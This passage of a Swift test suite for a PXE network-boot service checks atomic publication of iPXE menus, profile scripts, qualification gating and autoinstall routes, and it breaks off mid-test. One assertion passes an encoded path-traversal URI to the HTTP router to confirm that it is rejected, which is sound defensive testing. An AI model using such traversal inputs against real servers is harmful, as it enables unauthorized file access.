import CryptoKit
import Darwin
import Foundation
import PXECore
import Testing
@testable import PXEServiceKit

@Suite("Atomic boot publication", .serialized)
struct BootPublicationTests {
    @Test("empty metadata catalogue does not create unmanifested profile content")
    func emptyMetadataCatalogueSealsWithoutAnEmptyProfilesDirectory() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let publisher = fixture.publisher()

        let publication = try await publisher.publishCatalogue(
            catalog: ImageCatalog(revision: 1, images: []),
            profiles: [],
            serverAddress: "192.0.2.80",
            httpPort: 8080
        )

        #expect(!FileManager.default.fileExists(
            atPath: publication.generationURL
                .appendingPathComponent("Profiles", isDirectory: true)
                .path
        ))
        #expect(try await publisher.validatedActivePublication()?.generationID
            == publication.generationID)
    }

    @Test("publisher honors exact retained qualification instead of static fallback")
    func publisherHonorsExactQualificationEvidence() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        var image = try fixture.makeReadyImage(name: "Ubuntu qualified")
        image.classification.family = .ubuntu
        image.classification.version = "24.04.4"
        image.classification.recipeID = "org.pxestudio.ubuntu.lts"

        let ubuntuRecipe = try #require(
            PXECore.BootRecipeManifest.builtIn.recipes.first {
                $0.id == "org.pxestudio.ubuntu.lts"
            }
        )
        let manifest = PXECore.BootRecipeManifest(
            recipes: [PublicationFixture.recipeManifest.recipes[0], ubuntuRecipe]
        )
        let profile = PXECore.BootProfile(
            name: "Ubuntu qualified Manual",
            imageID: image.id,
            isDefault: true,
            allowedFirmware: [.legacyBIOS],
            installMode: .manual,
            createdAt: Date(timeIntervalSince1970: 100),
            updatedAt: Date(timeIntervalSince1970: 100)
        )
        let campaignID = UUID()
        let profileSHA256 = try QualificationPublicationContext.profileSHA256(profile)
        func dimensions(generationID: UUID) -> PXECore.QualificationEvidenceDimensions {
            PXECore.QualificationEvidenceDimensions(
                campaignID: campaignID,
                imageFamily: .ubuntu,
                imageSHA256: image.sha256 ?? "",
                imageByteCount: image.byteCount,
                recipeID: image.classification.recipeID,
                recipeManifestSHA256: String(repeating: "a", count: 64),
                appBuild: "test-app",
                helperBuild: "test-helper",
                sourceCommit: String(repeating: "1", count: 40),
                packageSHA256: String(repeating: "2", count: 64),
                appSHA256: String(repeating: "3", count: 64),
                helperSHA256: String(repeating: "4", count: 64),
                toolchainSHA256: String(repeating: "b", count: 64),
                profileID: profile.id,
                profileRevision: profile.revision,
                profileSHA256: profileSHA256,
                generationID: generationID,
                captureGenerationManifestSHA256: String(repeating: "5", count: 64),
                firmware: .legacyBIOS,
                secureBoot: false,
                machineIdentifier: "test-machine",
                topologySHA256: String(repeating: "c", count: 64),
                clientArchitecture: .x86_64,
                installMode: .manual
            )
        }
        let artifact = PXECore.QualificationEvidenceArtifact(
            relativePath: "evidence/manifest.json",
            sha256: String(repeating: "d", count: 64),
            byteCount: 1,
            classification: .manifest
        )
        let evidence = PXECore.BootEvidenceManifest(
            captureFilter: "udp port 67 or udp port 4011",
            terminalOutcome: "fixture boot reached the retained test outcome",
            artifacts: [artifact],
            capturedAt: Date()
        )
        let records = [
            PXECore.QualificationEvidenceRecord(
                gate: .q0,
                status: .passed,
                dimensions: dimensions(generationID: UUID()),
                bootEvidence: evidence,
                retainedArtifacts: [artifact],
                authorityID: "test-authority"
            ),
            PXECore.QualificationEvidenceRecord(
                gate: .q1,
                status: .passed,
                dimensions: dimensions(generationID: UUID()),
                bootEvidence: evidence,
                retainedArtifacts: [artifact],
                authorityID: "test-authority"
            ),
        ]
        let campaign = PXECore.QualificationCampaignRecord(
            id: campaignID,
            displayName: "Ubuntu qualified Manual",
            evidenceRecordIDs: records.map(\.id),
            authorityID: "test-authority"
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            recipeManifest: manifest,
            recipePackManifestSHA256: String(repeating: "a", count: 64),
            publicationBlockReasonForFamily: PXECore.BootClientPublicationPolicy.blockReason,
            qualificationRecords: records,
            qualificationCampaigns: [campaign],
            qualificationRuntimeIdentity: QualificationRuntimeCandidateIdentity(
                appBuild: "test-app",
                helperBuild: "test-helper",
                appSHA256: String(repeating: "3", count: 64),
                helperSHA256: String(repeating: "4", count: 64)
            )
        )
        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [profile],
            serverAddress: "192.0.2.80",
            httpPort: 8080
        )
        let menu = try String(
            contentsOf: publication.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(menu.contains(profile.id.uuidString.lowercased()))
        let generationManifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
        )
        #expect(generationManifest.publicationKind == .normal)
        #expect(generationManifest.qualificationAdmissions?.count == 1)
        #expect(Set(generationManifest.qualificationAdmissions?.first?.captureGenerationIDs ?? []).count == 2)

        let revokedQ1 = try records[1].revoked(reason: "Q1 route withdrawn")
        await publisher.updateQualificationAuthority(
            records: [records[0], revokedQ1],
            campaigns: [campaign]
        )
        let reduced = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [profile],
            serverAddress: "192.0.2.80",
            httpPort: 8080
        )
        let reducedMenu = try String(
            contentsOf: reduced.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(!reducedMenu.contains(profile.id.uuidString.lowercased()))
    }

    @Test("qualification capture publishes only the exact Ubuntu image and firmware")
    func qualificationCaptureFiltersExactImageAndFirmware() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        var image = try fixture.makeReadyImage(name: "Ubuntu capture target")
        image.classification.family = .ubuntu
        image.classification.version = "24.04.4"
        image.classification.recipeID = "org.pxestudio.ubuntu.lts"
        var other = try fixture.makeReadyImage(name: "Ubuntu excluded target")
        other.classification.family = .ubuntu
        other.classification.version = "24.04.4"
        other.classification.recipeID = "org.pxestudio.ubuntu.lts"
        let ubuntuRecipe = try #require(
            PXECore.BootRecipeManifest.builtIn.recipes.first {
                $0.id == "org.pxestudio.ubuntu.lts"
            }
        )
        let manifest = PXECore.BootRecipeManifest(
            recipes: [PublicationFixture.recipeManifest.recipes[0], ubuntuRecipe]
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            recipeManifest: manifest,
            publicationBlockReasonForFamily: { _ in .ubuntuQ0Q1EvidenceRequired },
            qualificationCaptureImageID: image.id,
            qualificationCaptureFirmware: .legacyBIOS
        )
        let captureProfile = PXECore.BootProfile(
            name: "Ubuntu capture",
            imageID: image.id,
            isDefault: false,
            allowedFirmware: [.legacyBIOS]
        )
        let secondCaptureProfile = PXECore.BootProfile(
            name: "Ubuntu capture alternate",
            imageID: image.id,
            isDefault: false,
            sortOrder: 1,
            allowedFirmware: [.legacyBIOS]
        )

        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image, other]),
            profiles: [captureProfile, secondCaptureProfile],
            serverAddress: "192.0.2.80",
            httpPort: 8080
        )
        let manifestData = try Data(
            contentsOf: publication.generationURL.appendingPathComponent("manifest.json")
        )
        let generationManifest = try JSONDecoder().decode(BootGenerationManifest.self, from: manifestData)
        #expect(generationManifest.imageIDs == [image.id])
        let menuEntries = try #require(generationManifest.menuEntries)
        #expect(menuEntries.count == 1)
        let menuEntry = try #require(menuEntries.first)
        #expect(menuEntry.imageID == image.id)
        #expect(menuEntry.allowedFirmware == [.legacyBIOS])
        #expect(generationManifest.profileIDs == [captureProfile.id])
        #expect(generationManifest.menuDefaultEntryID == "profile-\(captureProfile.id.uuidString.lowercased())")
    }

    @Test("UEFI qualification capture binds the exact requested profile")
    func qualificationCaptureBindsExactUEFIProfile() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        var image = try fixture.makeReadyImage(name: "UEFI capture target")
        image.classification.family = .ubuntu
        image.classification.version = "24.04.4"
        image.classification.recipeID = "org.pxestudio.ubuntu.lts"
        let ubuntuRecipe = try #require(
            PXECore.BootRecipeManifest.builtIn.recipes.first {
                $0.id == "org.pxestudio.ubuntu.lts"
            }
        )
        let manifest = PXECore.BootRecipeManifest(
            recipes: [PublicationFixture.recipeManifest.recipes[0], ubuntuRecipe]
        )
        let targetProfile = PXECore.BootProfile(
            name: "UEFI capture target",
            imageID: image.id,
            isDefault: false,
            allowedFirmware: [.uefiX64]
        )
        let alternateProfile = PXECore.BootProfile(
            name: "UEFI capture alternate",
            imageID: image.id,
            isDefault: false,
            sortOrder: 1,
            allowedFirmware: [.uefiX64]
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            recipeManifest: manifest,
            publicationBlockReasonForFamily: { _ in .ubuntuQ0Q1EvidenceRequired },
            qualificationCaptureImageID: image.id,
            qualificationCaptureProfileID: targetProfile.id,
            qualificationCaptureFirmware: .uefiX64
        )

        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [targetProfile, alternateProfile],
            serverAddress: "192.0.2.80",
            httpPort: 8080
        )
        let generationManifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
        )
        #expect(generationManifest.profileIDs == [targetProfile.id])
        #expect(generationManifest.menuEntries?.map(\.profileID) == [targetProfile.id])
        #expect(generationManifest.menuEntries?.map(\.allowedFirmware) == [[.uefiX64]])
    }

    @Test("Ubuntu automated profile publishes a sealed NoCloud route pair")
    func ubuntuAutomatedProfilePublishesNoCloudRoutes() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let reference = try PXECore.RecipePackManifest.builtInUbuntuAutomatedInstallReference()
        var image = try fixture.makeReadyImage(name: "Ubuntu automated route")
        image.classification.family = .ubuntu
        image.classification.version = "24.04.4"
        image.classification.recipeID = "org.pxestudio.ubuntu.lts"
        image.classification.recipePackID = reference.recipePack.packID
        image.classification.recipePackVersion = reference.recipePack.version.description
        image.classification.recipePackManifestSHA256 = reference.recipePackManifestSHA256

        let supportRoot = fixture.root
            .appendingPathComponent("Support/Packs", isDirectory: true)
            .appendingPathComponent(reference.recipePack.packID, isDirectory: true)
            .appendingPathComponent(reference.recipePack.version.description, isDirectory: true)
            .appendingPathComponent("Assets", isDirectory: true)
        let supportURL = reference.bundleAsset.relativePath.components.reduce(supportRoot) {
            $0.appendingPathComponent($1, isDirectory: false)
        }
        try FileManager.default.createDirectory(
            at: supportURL.deletingLastPathComponent(),
            withIntermediateDirectories: true
        )
        try PXECore.RecipePackManifest.builtInUbuntuAutoinstallAssetData.write(to: supportURL)
        try FileManager.default.setAttributes([.posixPermissions: 0o644], ofItemAtPath: supportURL.path)

        let profile = PXECore.BootProfile(
            name: "Ubuntu unattended",
            imageID: image.id,
            isDefault: true,
            allowedFirmware: [.uefiX64],
            kernelArguments: [
                "ip=dhcp",
                "boot=casper",
                "autoinstall",
                "ds=nocloud-net;s=http://192.0.2.10:9090/unattended/E5A5E050-0005-4000-8000-000000000005/",
            ],
            installMode: .automated,
            automatedInstall: reference
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            recipeManifest: .builtIn,
            recipePackID: reference.recipePack.packID,
            recipePackVersion: reference.recipePack.version.description,
            recipePackManifestSHA256: reference.recipePackManifestSHA256,
            requireRecipePackBinding: true,
            publicationBlockReasonForFamily: { _ in nil }
        )

        let publication = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [profile],
            serverAddress: "192.0.2.80",
            httpPort: 8080,
            minimumFreeSpaceReserve: 0
        )
        let manifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
        )
        let unattendedAssets = manifest.assets.filter { $0.route.hasPrefix("/unattended/") }
        #expect(Set(unattendedAssets.map(\.route)) == [
            "/unattended/\(profile.id.uuidString)/user-data",
            "/unattended/\(profile.id.uuidString)/meta-data",
        ])
        #expect(Set(unattendedAssets.map(\.relativePath)) == [
            "Payloads/Unattended/\(profile.id.uuidString)/user-data",
            "Payloads/Unattended/\(profile.id.uuidString)/meta-data",
        ])
        let profileScript = try String(
            contentsOf: publication.generationURL.appendingPathComponent(
                "Profiles/\(profile.id.uuidString).ipxe"
            ),
            encoding: .utf8
        )
        #expect(profileScript.contains("autoinstall"))
        #expect(profileScript.contains("/unattended/\(profile.id.uuidString)/"))
        #expect(profileScript.contains(" --- "))
        #expect(!profileScript.contains("E5A5E050-0005-4000-8000-000000000005"))
        #expect(profileScript.components(separatedBy: "ds=nocloud-net").count == 2)

        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        for filename in ["user-data", "meta-data"] {
            #expect(
                try router.route(uri: "/unattended/\(profile.id.uuidString)/\(filename)")
                    == .file(publication.generationURL.appendingPathComponent(
                        "Payloads/Unattended/\(profile.id.uuidString)/\(filename)"
                    ))
            )
        }
        try assertSealedGeneration(publication)
    }

    @Test("persistent profiles author exact menu order, default, timeout, and typed scripts")
    func profileAuthoredPublication() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let ubuntu = try fixture.makeReadyImage(name: "Ubuntu image")
        let recovery = try fixture.makeReadyImage(name: "Recovery image")
        let recoveryProfile = PXECore.BootProfile(
            name: "Recovery first",
            imageID: recovery.id,
            isDefault: true,
            sortOrder: 0,
            timeoutSeconds: 13,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper", "quiet"]
        )
        let installProfile = PXECore.BootProfile(
            name: "Install Ubuntu",
            imageID: ubuntu.id,
            sortOrder: 1,
            allowedFirmware: [.legacyBIOS, .uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"]
        )
        let hiddenProfile = PXECore.BootProfile(
            name: "Hidden",
            imageID: ubuntu.id,
            isEnabled: false,
            sortOrder: 2,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"]
        )
        let endpoint = try PXECore.HTTPServerEndpoint(
            address: PXECore.IPv4Address("192.0.2.60"),
            port: 8080
        )

        let publication = try await fixture.publisher().publish(
            catalog: ImageCatalog(revision: 9, images: [ubuntu, recovery]),
            profiles: [installProfile, hiddenProfile, recoveryProfile],
            serverAddress: endpoint.address.rawValue,
            httpPort: endpoint.port
        )
        let menu = try String(
            contentsOf: publication.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        let recoveryID = "profile-\(recoveryProfile.id.uuidString.lowercased())"
        let installID = "profile-\(installProfile.id.uuidString.lowercased())"
        let expectedMenu = try PXECore.IPXEScriptRenderer.renderMenu(
            endpoint: endpoint,
            entries: [
                try PXECore.IPXEMenuEntry(
                    id: recoveryID,
                    title: recoveryProfile.name,
                    subtitle: recovery.classification.version,
                    allowedFirmware: recoveryProfile.allowedFirmware,
                    scriptPath: PXECore.ManagedRelativePath(
                        "boot/profile/\(recoveryProfile.id.uuidString).ipxe"
                    )
                ),
                try PXECore.IPXEMenuEntry(
                    id: installID,
                    title: installProfile.name,
                    subtitle: ubuntu.classification.version,
                    allowedFirmware: installProfile.allowedFirmware,
                    scriptPath: PXECore.ManagedRelativePath(
                        "boot/profile/\(installProfile.id.uuidString).ipxe"
                    )
                ),
            ],
            title: "IPXease",
            defaultEntryID: recoveryID,
            timeoutMilliseconds: 13_000
        )
        #expect(menu == expectedMenu)
        #expect(!menu.contains(hiddenProfile.id.uuidString.lowercased()))
        let biosStart = try #require(menu.range(of: ":menu_pcbios\n"))
        let uefiStart = try #require(menu.range(of: ":menu_uefi_x64\n"))
        let unsupportedStart = try #require(menu.range(of: ":menu_unsupported\n"))
        let biosMenu = menu[biosStart.lowerBound..<uefiStart.lowerBound]
        let uefiMenu = menu[uefiStart.lowerBound..<unsupportedStart.lowerBound]
        #expect(!biosMenu.contains("item \(recoveryID)"))
        #expect(biosMenu.contains("item \(installID)"))
        #expect(biosMenu.contains("--default local"))
        #expect(uefiMenu.contains("item \(recoveryID)"))
        #expect(uefiMenu.contains("item \(installID)"))
        #expect(uefiMenu.contains("--default \(recoveryID)"))

        let recoveryScript = try String(
            contentsOf: publication.generationURL.appendingPathComponent(
                "Profiles/\(recoveryProfile.id.uuidString).ipxe"
            ),
            encoding: .utf8
        )
        #expect(recoveryScript.contains(" quiet ") || recoveryScript.contains(" quiet\n"))
        let manifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
        )
        #expect(manifest.profileIDs == [recoveryProfile.id, installProfile.id])
        #expect(Set(manifest.imageIDs) == [ubuntu.id, recovery.id])
        #expect(manifest.schemaVersion == BootGenerationManifest.currentSchemaVersion)
        #expect(manifest.menuDefaultEntryID == recoveryID)
        #expect(manifest.menuTimeoutMilliseconds == 13_000)
        #expect(manifest.menuEntries?.map(\.id) == [recoveryID, installID])
        #expect(manifest.menuEntries?.map(\.profileID) == [recoveryProfile.id, installProfile.id])
        #expect(manifest.menuEntries?.map(\.imageID) == [recovery.id, ubuntu.id])
        #expect(manifest.menuEntries?.map(\.allowedFirmware) == [
            recoveryProfile.allowedFirmware,
            installProfile.allowedFirmware,
        ])
        #expect(manifest.scripts.allSatisfy {
            $0.route == "/boot/menu.ipxe" || $0.route.hasPrefix("/boot/profile/")
        })
        let router = try HTTPAssetRouter(contentRoot: fixture.root)
        #expect(
            try router.route(uri: "/boot/profile/\(recoveryProfile.id.uuidString).ipxe")
                == .file(publication.generationURL.appendingPathComponent(
                    "Profiles/\(recoveryProfile.id.uuidString).ipxe"
                ))
        )
        #expect(
            try router.route(uri: "/boot/profile/\(installProfile.id.uuidString).ipxe")
                == .file(publication.generationURL.appendingPathComponent(
                    "Profiles/\(installProfile.id.uuidString).ipxe"
                ))
        )
        guard case .file(_, let routedResource) = try router.openRoute(
            uri: "/boot/profile/\(recoveryProfile.id.uuidString).ipxe"
        ) else {
            Issue.record("Expected the published profile script to resolve as a file route.")
            return
        }
        #expect(
            routedResource
                == HTTPTransferResource(kind: .imageScript, profileID: recoveryProfile.id)
        )
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/profile/not-a-uuid.ipxe")
        }
        #expect(throws: ServiceError.self) {
            try router.route(uri: "/boot/profile/\(recoveryProfile.id.uuidString)%2f..%2fmenu.ipxe")
        }
        let activeMenu = try await fixture.publisher().activeMenuPublicationSnapshot(
            catalog: ImageCatalog(revision: 9, images: [ubuntu, recovery]),
            profiles: [installProfile, hiddenProfile, recoveryProfile],
            observedAt: Date(timeIntervalSince1970: 10)
        )
        #expect(activeMenu.state == .active)
        #expect(activeMenu.generationID == publication.generationID)
        #expect(activeMenu.desiredMatchesActive == true)
        #expect(activeMenu.entries.map(\.id) == [recoveryID, installID])
        #expect(activeMenu.defaultEntryID == recoveryID)
        try assertSealedGeneration(publication)

        // Retained schema-v2 generations remain readable, but deliberately do
        // not reconstruct menu metadata from mutable catalog state.
        try rewriteAsSchemaV2Generation(publication.generationURL)
        let retained = try await fixture.publisher().validatedActivePublication()
        #expect(retained?.generationID == publication.generationID)
        let legacyMenu = try await fixture.publisher().activeMenuPublicationSnapshot(
            catalog: ImageCatalog(revision: 9, images: [ubuntu, recovery]),
            profiles: [installProfile, hiddenProfile, recoveryProfile],
            observedAt: Date(timeIntervalSince1970: 11)
        )
        #expect(legacyMenu.state == .unavailable)
        #expect(legacyMenu.entries.isEmpty)
        #expect(legacyMenu.reason?.contains("predates") == true)
    }

    @Test("invalid profile policy never replaces the active generation")
    func invalidProfilePolicyPreservesActiveGeneration() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Stable profile image")
        let stableProfile = PXECore.BootProfile(
            name: "Stable",
            imageID: image.id,
            isDefault: true,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"]
        )
        let publisher = fixture.publisher()
        let stable = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [stableProfile],
            serverAddress: "192.0.2.61",
            httpPort: 8080
        )
        let stableDigest = try publicationDigest(stable.generationURL.appendingPathComponent("menu.ipxe"))
        let duplicateDefault = PXECore.BootProfile(
            name: "Conflicting default",
            imageID: image.id,
            isDefault: true,
            sortOrder: 1,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"]
        )

        await #expect(throws: ServiceError.self) {
            try await publisher.publish(
                catalog: ImageCatalog(revision: 2, images: [image]),
                profiles: [stableProfile, duplicateDefault],
                serverAddress: "192.0.2.61",
                httpPort: 8080
            )
        }
        #expect(try activeGenerationID(in: fixture.root) == stable.generationID)
        #expect(try publicationDigest(stable.generationURL.appendingPathComponent("menu.ipxe")) == stableDigest)
        #expect(try generationIDs(in: fixture.root) == [stable.generationID])
    }

    @Test("disabled stale profiles do not block the enabled client menu")
    func disabledStaleProfileDoesNotBlockPublication() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Enabled profile image")
        let enabled = PXECore.BootProfile(
            name: "Enabled",
            imageID: image.id,
            isDefault: true,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"]
        )
        let disabled = PXECore.BootProfile(
            name: "Retained disabled draft",
            imageID: UUID(),
            isEnabled: false,
            sortOrder: 1,
            allowedFirmware: [.legacyBIOS],
            customScript: "#!ipxe\nexit"
        )

        let publication = try await fixture.publisher().publish(
            catalog: ImageCatalog(revision: 1, images: [image]),
            profiles: [disabled, enabled],
            serverAddress: "192.0.2.62",
            httpPort: 8080
        )
        let manifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: publication.generationURL.appendingPathComponent("manifest.json"))
        )
        #expect(manifest.profileIDs == [enabled.id])
        #expect(manifest.imageIDs == [image.id])
        #expect(!manifest.scripts.contains { $0.route.contains(disabled.id.uuidString) })
        try assertSealedGeneration(publication)
    }

    @Test("unqualified Ubuntu and demoted Windows activate an empty replacement at zero snapshot capacity")
    func clientQualificationFiltersProfiles() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let eligible = try fixture.makeReadyImage(name: "Eligible publication fixture")
        var ubuntu = try fixture.makeReadyImage(name: "Ubuntu candidate")
        ubuntu.classification.family = .ubuntu
        ubuntu.classification.displayName = "Ubuntu 24.04.4 candidate"
        ubuntu.classification.version = "24.04.4"
        ubuntu.classification.recipeID = "org.pxestudio.ubuntu.lts"
        var windows = try fixture.makeReadyImage(name: "Windows candidate")
        windows.classification.family = .windows11
        windows.classification.displayName = "Windows 11 LTSC candidate"
        let windowsProfile = PXECore.BootProfile(
            name: "Windows candidate",
            imageID: windows.id,
            isDefault: true,
            sortOrder: 0,
            timeoutSeconds: 17,
            allowedFirmware: [.uefiX64],
            kernelArguments: windows.classification.kernelArguments ?? []
        )
        let ubuntuProfile = PXECore.BootProfile(
            name: "Ubuntu candidate",
            imageID: ubuntu.id,
            sortOrder: 1,
            timeoutSeconds: 9,
            allowedFirmware: [.legacyBIOS, .uefiX64],
            kernelArguments: ubuntu.classification.kernelArguments ?? []
        )
        let eligibleProfile = PXECore.BootProfile(
            name: "Eligible fixture",
            imageID: eligible.id,
            sortOrder: 2,
            timeoutSeconds: 9,
            allowedFirmware: [.legacyBIOS, .uefiX64],
            kernelArguments: eligible.classification.kernelArguments ?? []
        )
        let publisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            recipeManifest: PublicationFixture.recipeManifest,
            publicationBlockReasonForFamily: { family in
                family == .debian ? nil : PXECore.BootClientPublicationPolicy.blockReason(for: family)
            }
        )

        let mixed = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [windows, ubuntu, eligible]),
            profiles: [windowsProfile, ubuntuProfile, eligibleProfile],
            serverAddress: "192.0.2.64",
            httpPort: 8080,
            minimumFreeSpaceReserve: 0
        )
        let mixedManifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: mixed.generationURL.appendingPathComponent("manifest.json"))
        )
        let mixedMenu = try String(
            contentsOf: mixed.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        let eligibleEntryID = "profile-\(eligibleProfile.id.uuidString.lowercased())"
        #expect(mixedManifest.profileIDs == [eligibleProfile.id])
        #expect(mixedManifest.imageIDs == [eligible.id])
        #expect(mixedMenu.contains("--default \(eligibleEntryID)"))
        #expect(!mixedMenu.contains(windowsProfile.id.uuidString.lowercased()))
        #expect(!mixedMenu.contains(ubuntuProfile.id.uuidString.lowercased()))
        #expect(!FileManager.default.fileExists(atPath: mixed.generationURL.appendingPathComponent(
            "Profiles/\(windowsProfile.id.uuidString).ipxe"
        ).path))

        windows.state = .actionRequired
        let constrainedPublisher = BootScriptPublisher(
            libraryRoot: fixture.root,
            faultInjector: { _, _ in },
            availableCapacity: { _ in 0 },
            recipeManifest: PublicationFixture.recipeManifest,
            publicationBlockReasonForFamily: { family in
                family == .debian ? nil : PXECore.BootClientPublicationPolicy.blockReason(for: family)
            }
        )
        let empty = try await constrainedPublisher.publish(
            catalog: ImageCatalog(revision: 2, images: [windows, ubuntu]),
            profiles: [windowsProfile, ubuntuProfile],
            serverAddress: "192.0.2.64",
            httpPort: 8080,
            minimumFreeSpaceReserve: 0
        )
        let emptyManifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: empty.generationURL.appendingPathComponent("manifest.json"))
        )
        let emptyMenu = try String(
            contentsOf: empty.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(emptyManifest.profileIDs == [])
        #expect(emptyManifest.imageIDs.isEmpty)
        #expect(!emptyMenu.contains(windowsProfile.id.uuidString.lowercased()))
        #expect(!emptyMenu.contains(ubuntuProfile.id.uuidString.lowercased()))
        #expect(empty.previousGenerationID == mixed.generationID)
        #expect(throws: ServiceError.self) {
            try HTTPAssetRouter(contentRoot: fixture.root).route(
                uri: "/boot/profile/\(eligibleProfile.id.uuidString).ipxe"
            )
        }
        try assertSealedGeneration(empty)

        // A previously eligible profile can outlive a later catalog demotion.
        // Publication must replace the old generation with an empty one rather
        // than preserving a stale route or failing on the demoted image state.
        var demotedProfile = eligibleProfile
        demotedProfile.isDefault = true
        var demotedImage = eligible
        demotedImage.state = .actionRequired
        let demoted = try await constrainedPublisher.publish(
            catalog: ImageCatalog(revision: 3, images: [demotedImage]),
            profiles: [demotedProfile],
            serverAddress: "192.0.2.64",
            httpPort: 8080,
            minimumFreeSpaceReserve: 0
        )
        let demotedManifest = try JSONDecoder().decode(
            BootGenerationManifest.self,
            from: Data(contentsOf: demoted.generationURL.appendingPathComponent("manifest.json"))
        )
        #expect(demotedManifest.profileIDs == [])
        #expect(demotedManifest.imageIDs.isEmpty)
        #expect(demoted.previousGenerationID == empty.generationID)
        #expect(throws: ServiceError.self) {
            try HTTPAssetRouter(contentRoot: fixture.root).route(
                uri: "/boot/profile/\(demotedProfile.id.uuidString).ipxe"
            )
        }
        try assertSealedGeneration(demoted)
    }

    @Test("automated profiles fail closed before scripts or generations are published")
    func automatedProfilePublicationFailsClosed() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let image = try fixture.makeReadyImage(name: "Automated draft image")
        let profile = PXECore.BootProfile(
            name: "Automated install",
            imageID: image.id,
            isDefault: true,
            allowedFirmware: [.uefiX64],
            kernelArguments: ["ip=dhcp", "boot=casper"],
            installMode: .automated,
            automatedInstall: .init(
                adapter: .ubuntuAutoinstall,
                recipePack: .init(
                    packID: "org.example.automation",
                    version: PXECore.SemanticVersion("1.0.0")!
                ),
                recipePackManifestSHA256: String(repeating: "a", count: 64),
                bundleAsset: .init(
                    relativePath: try PXECore.ManagedRelativePath("automation/config.pxebundle"),
                    byteCount: 4_096,
                    sha256: String(repeating: "b", count: 64)
                )
            )
        )
        let publisher = fixture.publisher()

        await #expect(throws: ServiceError.self) {
            _ = try await publisher.publish(
                catalog: ImageCatalog(revision: 1, images: [image]),
                profiles: [profile],
                serverAddress: "192.0.2.63",
                httpPort: 8080,
                minimumFreeSpaceReserve: 0
            )
        }

        #expect(!FileManager.default.fileExists(
            atPath: fixture.root.appendingPathComponent("Boot/Active").path
        ))
        let generations = fixture.root.appendingPathComponent("Boot/Generations")
        #expect((try? FileManager.default.contentsOfDirectory(atPath: generations.path))?.isEmpty == true)
    }

    @Test("complete immutable generations switch atomically and revoke removed routes")
    func completeGenerationSwitch() async throws {
        let fixture = try PublicationFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let firstImage = try fixture.makeReadyImage(name: "First")
        let secondImage = try fixture.makeReadyImage(name: "Second")
        let publisher = fixture.publisher()

        let first = try await publisher.publish(
            catalog: ImageCatalog(revision: 1, images: [firstImage, secondImage]),
            serverAddress: "192.0.2.10",
            httpPort: 8080
        )
        #expect(first.catalogRevision == 1)
        #expect(first.previousGenerationID == nil)
        #expect(try publicationMode(fixture.root.appendingPathComponent("Boot")) == 0o710)
        #expect(try publicationMode(fixture.root.appendingPathComponent("Boot/Generations")) == 0o710)
        try assertSealedGeneration(first)

        let firstMenu = try String(
            contentsOf: first.generationURL.appendingPathComponent("menu.ipxe"),
            encoding: .utf8
        )
        #expect(firstMenu.contains(firstImage.id.uuidString.lowercased()))
        #expect(firstMenu.contains(secondImage.id.uuidString.lowercased()))
